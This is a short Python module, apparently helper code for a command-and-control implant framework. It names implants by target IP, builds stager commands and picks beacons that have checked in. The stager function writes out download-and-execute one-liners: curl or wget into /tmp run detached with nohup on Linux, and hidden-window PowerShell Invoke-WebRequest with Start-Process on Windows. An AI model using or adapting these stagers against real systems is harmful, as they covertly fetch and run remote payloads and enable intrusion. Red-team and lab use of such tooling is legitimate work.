import re


def implant_name(transport: str, os_: str, target_ip: str, run_id: str) -> str:
    raw = f"slv_{transport}_{os_}_{target_ip.replace('.', '_')}_{run_id}"
    return re.sub(r"[^a-z0-9_]", "_", raw.lower())


def build_stager_cmd(os_: str, url: str, name: str) -> str:
    if os_ == "linux":
        p = f"/tmp/{name}"
        return (f"( curl -fsS {url} -o {p} || wget -qO {p} {url} ) && "
                f"chmod +x {p} && setsid nohup {p} >/dev/null 2>&1 < /dev/null &")
    if os_ == "windows":
        p = f"$env:TEMP\\{name}"
        return ("powershell -NoP -W Hidden -C "
                f"\"Invoke-WebRequest -UseBasicParsing {url} -OutFile '{p}'; "
                f"Start-Process -WindowStyle Hidden '{p}'\"")
    raise ValueError(f"unknown os: {os_}")


def pick_beacon(items, name, run_start):
    for it in items:
        if getattr(it, "name", None) == name and getattr(it, "first_contact", 0) >= run_start:
            return it
    return None
